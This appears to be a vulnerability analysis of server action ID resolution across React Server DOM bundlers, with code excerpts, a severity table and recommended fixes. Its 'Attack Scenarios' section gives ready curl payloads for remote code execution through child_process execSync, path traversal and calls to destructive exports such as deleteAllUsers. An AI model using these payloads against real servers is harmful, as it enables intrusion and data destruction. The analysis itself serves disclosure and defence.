# Vulnerability Analysis Across All React Server DOM Bundlers

## Summary Table

| Bundler | Manifest Validation | Vulnerability | Severity |
|---------|---------------------|---------------|----------|
| **Webpack (Node)** | ❌ None (`ServerManifest = void`) | Full RCE - arbitrary module import | **Critical** |
| **ESM** | ⚠️ Prefix check only | Path traversal via `../` | **High** |
| **Webpack (Browser)** | ⚠️ Module validated, export not | Export hijacking | **High** |
| **Turbopack** | ⚠️ Module validated, export not | Export hijacking | **High** |
| **Parcel** | ⚠️ Module validated, export not | Export hijacking | **High** |

**Key Finding**: ALL bundlers are vulnerable! Even those with manifest validation allow the attacker to control the **export name**, enabling calls to any export from a manifested module.

---

## Detailed Analysis

### 1. Webpack Node Bundler - **CRITICAL**

**File**: `packages/react-server-dom-webpack/src/client/ReactFlightClientConfigBundlerNode.js`

```javascript
export type ServerManifest = void;  // UNUSED!

export function resolveServerReference<T>(
  bundlerConfig: ServerManifest,  // void - never checked
  id: ServerReferenceId,
): ClientReference<T> {
  const idx = id.lastIndexOf('#');
  const specifier = id.slice(0, idx);  // Attacker controlled
  const name = id.slice(idx + 1);      // Attacker controlled
  return {specifier, name};  // Passed directly to import()
}
```

**Issue**: The manifest is literally `void` and never used. Any module specifier is accepted.

**Exploit**: `$ACTION_ID_node:child_process#execSync` or any absolute/relative path.

---

### 2. ESM Bundler - **HIGH**

**File**: `packages/react-server-dom-esm/src/client/ReactFlightClientConfigBundlerESM.js`

```javascript
export type ServerManifest = string; // Module root path (baseURL)

export function resolveServerReference<T>(
  config: ServerManifest,
  id: ServerReferenceId,
): ClientReference<T> {
  const baseURL: string = config;
  const idx = id.lastIndexOf('#');
  const exportName = id.slice(idx + 1);
  const fullURL = id.slice(0, idx);
  
  // Only checks if URL starts with baseURL
  if (!fullURL.startsWith(baseURL)) {
    throw new Error(
      'Attempted to load a Server Reference outside the hosted root.',
    );
  }
  return {specifier: fullURL, name: exportName};  // Still uses import()
}
```

**Issue**: Only validates that the path *starts with* `baseURL`. This is vulnerable to:

1. **Path traversal**: If `baseURL = "file:///app/server/"`, attacker can use:
   - `file:///app/server/../../../etc/passwd#default` (if import allows)
   - `file:///app/server/../../node_modules/some-pkg/dangerous.js#exec`

2. **Any module under the base**: Attacker can import ANY `.js`/`.mjs` file within the server directory, not just registered actions. Internal utilities, test files, config modules with side effects, etc.

**Exploit**: `$ACTION_ID_file:///app/server/internal/admin-utils.mjs#dangerousFunction`

---

### 3. Webpack Browser Bundler - EXPORT HIJACKING

**File**: `packages/react-server-dom-webpack/src/client/ReactFlightClientConfigBundlerWebpack.js`

```javascript
export function resolveServerReference<T>(
  bundlerConfig: ServerManifest,
  id: ServerReferenceId,
): ClientReference<T> {
  let name = '';
  let resolvedModuleData = bundlerConfig[id];
  if (resolvedModuleData) {
    name = resolvedModuleData.name;  // ✅ Name from manifest
  } else {
    const idx = id.lastIndexOf('#');
    if (idx !== -1) {
      name = id.slice(idx + 1);  // ❌ NAME FROM ATTACKER INPUT!
      resolvedModuleData = bundlerConfig[id.slice(0, idx)];
    }
    if (!resolvedModuleData) {
      throw new Error('Could not find the module...');
    }
  }
  return [resolvedModuleData.id, resolvedModuleData.chunks, name, ...];
}
```

**Issue**: When the full ID isn't found but the module part is, the export name comes from user input!

**Attack**: `$ACTION_ID_registered-module#anyExport` → calls `anyExport()` instead of intended action

---

### 4. Turbopack Bundler - EXPORT HIJACKING

**File**: `packages/react-server-dom-turbopack/src/client/ReactFlightClientConfigBundlerTurbopack.js`

Same pattern as Webpack Browser - the fallback path takes `name` from attacker input.

---

### 5. Parcel Bundler - EXPORT HIJACKING

**File**: `packages/react-server-dom-parcel/src/client/ReactFlightClientConfigBundlerParcel.js`

```javascript
export function resolveServerReference<T>(
  bundlerConfig: ServerManifest,
  ref: ServerReferenceId,
): ClientReference<T> {
  const idx = ref.lastIndexOf('#');
  const id = ref.slice(0, idx);
  const name = ref.slice(idx + 1);  // ❌ ALWAYS FROM ATTACKER INPUT!
  const bundles = bundlerConfig[id];
  if (!bundles) {
    throw new Error('Invalid server action: ' + ref);
  }
  return [id, name, bundles];  // Uses attacker-controlled name!
}
```

**Issue**: Parcel ALWAYS takes the export name from user input, never from the manifest!

---

## Attack Scenarios by Bundler

### Webpack Node (Critical)
```bash
# Direct RCE via node built-ins
curl -X POST http://target/ \
  -F '$ACTION_ID_node:child_process#execSync=' \
  -F '0=id'

# Import any local file
curl -X POST http://target/ \
  -F '$ACTION_ID_/app/server/internal/secret-admin.mjs#resetDB='
```

### ESM (High)
```bash
# Must start with baseURL but can access any file under it
# If baseURL is "file:///app/actions/"
curl -X POST http://target/ \
  -F '$ACTION_ID_file:///app/actions/../server/internal.mjs#exec=' \
  -F 'cmd=id'

# Or any unregistered module in the actions directory
curl -X POST http://target/ \
  -F '$ACTION_ID_file:///app/actions/test-utils.mjs#runTests='
```

### Webpack Browser / Turbopack / Parcel (High - Export Hijacking)
```bash
# Module must exist in manifest, but ANY export can be called!
# If manifest contains "user-actions" → intended export is "updateProfile"

# Attacker can call any other export from that module:
curl -X POST http://target/ \
  -F '$ACTION_ID_user-actions#deleteAllUsers=' \
  -F 'confirm=true'

# Or access debug/test exports:
curl -X POST http://target/ \
  -F '$ACTION_ID_user-actions#__debugDumpState='

# Or call internal utilities:
curl -X POST http://target/ \
  -F '$ACTION_ID_user-actions#runMigration='
```

**Real-world impact**: Many server modules have multiple exports - public APIs, 
internal utilities, debug helpers. The attacker can invoke ANY of them!

---

## Root Cause

The `$ACTION_ID_` code path in `ReactFlightActionServer.js` blindly trusts the client-provided ID:

```javascript
if (key.startsWith('$ACTION_ID_')) {
  const id = key.slice(11);
  action = loadServerReference(serverManifest, id, null);  // No pre-validation!
}
```

The problems are:

1. **Webpack Node**: Doesn't use the manifest at all - full RCE
2. **ESM**: Only does a weak prefix check - path traversal
3. **Webpack Browser/Turbopack/Parcel**: Validate module but NOT the export name - export hijacking

---

---

## Additional Vulnerability: Unsafe Property Access

All bundlers with manifest lookup have an additional issue:

```javascript
let resolvedModuleData = bundlerConfig[id];  // No hasOwnProperty check!
if (resolvedModuleData) {  // Prototype properties are truthy!
```

This allows accessing prototype properties:

| Action ID | Result | Bypasses Check? |
|-----------|--------|-----------------|
| `constructor` | `Object` constructor | ✅ Yes |
| `__proto__` | `Object.prototype` | ✅ Yes |
| `toString` | `Function` | ✅ Yes |
| `hasOwnProperty` | `Function` | ✅ Yes |

**Implications**:
1. **Bypass manifest validation**: Prototype properties are truthy, passing existence checks
2. **Function constructor access**: `constructor.constructor` = `Function`, enabling code creation
3. **Prototype pollution amplification**: If `Object.prototype` is polluted elsewhere, manifest lookup becomes exploitable

---

## Recommendations

1. **Use `Object.hasOwn()` or `Map`** for manifest lookups instead of direct property access
2. **Validate both module ID AND export name** against the manifest
3. **Canonicalize paths** before prefix checks (ESM)
4. **Require manifest for all bundlers** including Webpack Node
5. Consider adding cryptographic signatures to action IDs
